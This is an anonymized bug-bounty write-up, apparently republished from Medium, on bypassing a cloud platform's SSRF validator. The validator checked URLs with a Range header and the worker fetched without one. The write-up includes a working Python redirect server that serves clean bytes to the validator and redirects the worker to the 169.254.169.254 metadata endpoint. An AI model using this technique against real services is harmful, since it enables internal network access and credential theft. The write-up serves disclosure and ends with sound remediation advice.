# Range-Header TOCTOU

- **Source URL:** https://medium.com/@gemsabdul/range-header-toctou-how-one-http-header-difference-bypassed-a-cloud-ssrf-validator-79b135e61b93
- **Fetched from:** https://medium.com/feed/@gemsabdul
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15039 (id 15039)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
*When a URL validator probes with Range: bytes=0-0 and the background worker fetches with a plain GET, attackers can serve a clean file to the validator and redirect the worker anywhere.*

**Status:** Anonymized Technical Deep-Dive

**Category:** SSRF / TOCTOU / Cloud Infrastructure Security

**Key Lesson:** Never decouple URL validation from the actual HTTP fetch client

### **Why This Matters**

Server-Side Request Forgery (SSRF) defenses frequently fail not because the IP blocklist is missing, but because the code that validates the URL is not the code that fetches the final payload.

While auditing a cloud platform’s managed APIs (specifically a custom disk-image import feature and an uptime-checking service), I noticed a subtle architectural pattern shared by their centralized URL validation library:

1\. A synchronous validator performed a lightweight pre-flight check using Range: bytes=0-0 to inspect the URL and confirm it didn’t point to RFC 1918, loopback, or link-local (169.254.169.254) addresses.

2\. An asynchronous worker then downloaded or probed the actual URL — without sending a Range header and without re-validating redirect targets at the socket layer.

That single header difference turned a strict SSRF filter into a deterministic Time-of-Check to Time-of-Use (TOCTOU) bypass.

### **How I Found It**

I set up a simple HTTP logging endpoint and submitted its URL to the platform’s custom image-import tool. Looking at the incoming requests in real time, two completely distinct requests arrived seconds apart:

Request 1 (Synchronous Validator):

GET /image.qcow2 HTTP/1.1

User-Agent: Go-http-client/1.1

Range: bytes=0-0

Request 2 (Async Worker):

GET /image.qcow2 HTTP/1.1

User-Agent: Go-http-client/1.1

(No Range header)

Seeing Range: bytes=0-0 on the first request and its absence on the second raised an obvious question: What happens if the server responds cleanly to Range: bytes=0-0, and returns an HTTP 302 Found redirect when Range is absent?

#### **The Architecture Gap**

Attacker submits: http://attacker.example.com/payload

1. Sync Validator ──▶ GET /payload (Range: bytes=0-0)

Attacker Server ──▶ 200 OK (benign bytes / valid magic header)

Result: ✅ Validation passes!

2. Async Worker ──▶ GET /payload (No Range header)

Attacker Server ──▶ 302 Found -> Location: http://169.254.169.254/... (or internal host)

Result: 🔴 Worker follows redirect to internal network!

Because the validator only inspects the initial response and doesn’t bind the resolved IP or validate redirect hops inside the worker’s http.Client, both services trusted the validation step blindly.

#### **Proof-of-Concept Redirect Server**

A minimal Python handler demonstrates the differential response pattern used to verify the TOCTOU across multiple services sharing the same validation library:

from http.server import BaseHTTPRequestHandler, HTTPServer

class TOCTOURedirectHandler(BaseHTTPRequestHandler):

def do\_GET(self):

range\_hdr = self.headers.get("Range")

if range\_hdr:

# Request 1: Satisfy the synchronous validator

self.send\_response(200)

self.send\_header("Content-Type", "application/octet-stream")

self.send\_header("Content-Length", "4")

self.end\_headers()

self.wfile.write(b"QFI\xfb") # Benign header bytes

else:

# Request 2: Redirect the async worker

self.send\_response(302)

self.send\_header("Location", "http://169.254.169.254/latest/meta-data/")

self.end\_headers()

HTTPServer(("0.0.0.0", 8888), TOCTOURedirectHandler).serve\_forever()

#### **Systemic Impact Across Services**

Testing showed the exact same validation library pattern affected multiple independent microservices:

• **Disk Image Import Worker:** Bypassed URL validation to probe internal services and import attacker-controlled disk images despite strict IP blocklists.

• **Uptime Check Service:** Followed the unvalidated second-stage redirect to internal hostnames and exposed response behavior back to the caller.

### **How to Fix It (Engineering Takeaways)**

Patching SSRF by adding another regex or pre-flight check won’t stop TOCTOU or DNS rebinding. Robust SSRF defense requires eliminating the gap between check and use:

1\. Validate at the socket / DialContext level: In Go (or Python/Node), hook the HTTP transport’s custom dialer (net.Dialer.Control) so every TCP connection — including redirects and DNS resolutions — verifies the resolved IP is public right before connecting.

2\. **Disable or re-validate redirects inside CheckRedirect:** Never let the worker follow 301/302/307 redirects without running the exact same IP/scheme checks on every hop.

3\. **Eliminate dual-fetch validation:** Stream and inspect the first bytes directly from the single validated connection rather than making one HTTP request to validate and a second HTTP request to download.

Note: Target identifiers and infrastructure details in this article have been anonymized for responsible educational sharing.

[Range-Header TOCTOU: How One HTTP Header Difference Bypassed a Cloud SSRF Validator](https://infosecwriteups.com/range-header-toctou-how-one-http-header-difference-bypassed-a-cloud-ssrf-validator-79b135e61b93) was originally published in [InfoSec Write-ups](https://infosecwriteups.com) on Medium, where people are continuing the conversation by highlighting and responding to this story.
